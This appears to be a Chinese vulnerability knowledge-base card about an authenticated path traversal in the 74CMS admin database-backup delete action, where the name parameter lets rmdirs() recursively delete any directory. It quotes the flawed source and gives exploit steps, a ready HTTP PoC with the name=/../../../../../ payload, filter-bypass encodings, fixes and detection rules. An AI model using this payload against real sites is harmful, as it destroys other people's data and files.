---
id: web-php-74cms-admin-database-del-name-traversal-rmdirs
title: 74CMS 后台数据库删除 DatabaseController::del 把 name 直接拼到 DATABASE_BACKUP_PATH 交 rmdirs()：name=/../../../../../ 可递归删除任意目录（整站）
type: scenario
domain: web
path: web/php
technique: 74cms-admin-database-del-name-traversal-rmdirs
tags:
- php
- cms
- 74cms
- file-delete
- arbitrary-directory-deletion
- path-traversal
- rmdirs
- admin
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1378
  verified_at: '2026-12-18T20:01:48+08:00'
  notes: 已对照原文与 13 张截图核对：DatabaseController::del() 第 58-66 行源码（I('request.name') 仅 trim、强制数组、rmdirs(DATABASE_BACKUP_PATH.$val,true)）、GET /index.php?m=admin&c=database&a=del&name=/../../../../../ 的 PoC 与原文一致；截图 13 显示新建测试目录被递归删除，验证成立；dedup 复查 related 均为其它 CMS 的后台删除穿越卡（不同产品/不同入口），非同链；原文未写受影响版本，affected_versions 留空正确；关联的齐博/beescms/baijiacms/oa 等卡均存在。注意属需后台会话的破坏性利用，非资源耗尽类。
url: /docs/web/php/web-php-74cms-admin-database-del-name-traversal-rmdirs/
draft: false
kb_aliases:
- 74cms 任意文件夹删除
- 74cms 任意目录删除
- database del name 穿越
- rmdirs 递归删除 74cms
- m=admin&c=database&a=del
- 74cms 删站
---

## 一句话结论

74CMS 后台数据库管理器的删除动作 `/index.php?m=admin&c=database&a=del`（`Application/Admin/Controller/DatabaseController.class.php` 的 `del()`）把请求参数 `name` 只 `trim` 后就 `rmdirs(DATABASE_BACKUP_PATH.$val, true)` 递归删除；`name` 中直接放 `/../../../../../` 即可用 `..` 逃出备份目录，删除站点根目录乃至上级目录的任意文件夹（原文 PoC 可删除整站）。

## 原理

- **代码**（`DatabaseController.class.php` 第 58-66 行）：

```php
public function del(){
    $name = I('request.name','','trim');
    !$name && $this->error('请选择要删除的备份文件');
    !is_array($name) && $name = array($name);
    foreach ($name as $key => $val) {
        rmdirs(DATABASE_BACKUP_PATH.$val,true);
    }
    $this->success('删除备份文件成功！');
}
```

- `I('request.name','','trim')` 取 GET/POST 的 `name`，只做 `trim`；随后强制转数组并逐个 `rmdirs(DATABASE_BACKUP_PATH.$val, true)`（递归删目录）。
- `DATABASE_BACKUP_PATH` 是 `data/backup/database/` 这样的站内绝对/相对路径；`$val` 直接字符串拼接，`..` 由文件系统按路径语义解析，没有 `realpath` 前缀校验也没有 `basename` 白名单。
- 例：`name=/../../../../../` 拼成 `.../data/backup/database//../../../../../`，可一路退到站点根或更上层（层数取决于部署路径深度）；`rmdirs(..., true)` 递归清空所到目录。
- **前置**：`m=admin` 路由需要后台管理员会话（原文 PoC 带 PHPSESSID 管理员 Cookie）。属后台任意目录删除。
- 危害：直接删整站文件、删安装锁（可配合重装）、删配置/上传/日志目录；破坏性即最终效果。

## 触发条件

- 74CMS 后台已登录（管理员会话）。
- `m=admin&c=database&a=del` 接口可达，`name` 参数可控。
- Web 进程对目标目录有删除权限。

## 利用步骤

1. 登录 74CMS 后台，抓取数据库管理（备份列表）中删除备份的请求：`index.php?m=admin&c=database&a=del&name=<备份目录名>`。
2. 把 `name` 换成带 `/../../../../../` 的穿越值（`..` 层数按实际部署路径调整），发送请求。
3. 服务端执行 `rmdirs(DATABASE_BACKUP_PATH . '/../../../../../', true)`，目标目录被递归删除；响应 `删除备份文件成功！`。
4. 若目标是整站，用足够多的 `../` 到站点根（或直接到上级 web 目录）；也可指向单个目标目录。

## PoC

```http
GET /index.php?m=admin&c=database&a=del&name=/../../../../../ HTTP/1.1
Host: 127.0.0.1
Cookie: think_template=default; PHPSESSID=<admin session>; think_language=en
```

```text
# 拼路径示例
/data/backup/database/ + /../../../../../  -> 逐级上跳后 rmdirs(..., true) 递归删除
```

## 变体与关联

- 同类「后台删除备份接口把参数直拼备份目录 + rmdirs/unlink 穿越」：[[web-php-qibo-cms-admin-mysql-del-baktime-del-file-arbitrary-delete]]、[[web-php-beescms-admin-ajax-del-pic-traversal-unlink]]、[[web-generic-file-inclusion-baijiacms-database-backup-delete-base64-rmdirs]]、[[web-php-oa-dbbackup-del-choice-traversal]]。
- 同 CMS 相关：[[web-php-rce-74cms-site-domain-config-var-export-injection]]（74CMS 后台配置代码注入 getshell）。
- 变体：`name` 若被 WAF 拦 `../`，可试绝对路径、多次 `....//`、URL 编码 `%2e%2e%2f`（视 `I()` 过滤）；`name[]=` 数组形式同被接受。
- 边界：需后台会话；Web 进程无权限的目录删不掉；若接口被 CSRF/令牌校验外还做了路径归一化，则不成立。

## 检测与防御

- 修复：删除路径用 `realpath()` 归一化后强制断言位于 `DATABASE_BACKUP_PATH` 之内；`name` 只允许匹配已有备份目录名白名单（正则 `^\d{8}_\d+$`），拒绝 `/` 与 `..`。
- 加固：后台权限最小化与强口令；备份目录与站点分离、只读或不可写；关键文件/目录备份与只读挂载。
- 检测：`a=del` 请求的 `name` 含 `/`、`..`、`%2e`；短时间目录大面积消失（文件完整性监控）。
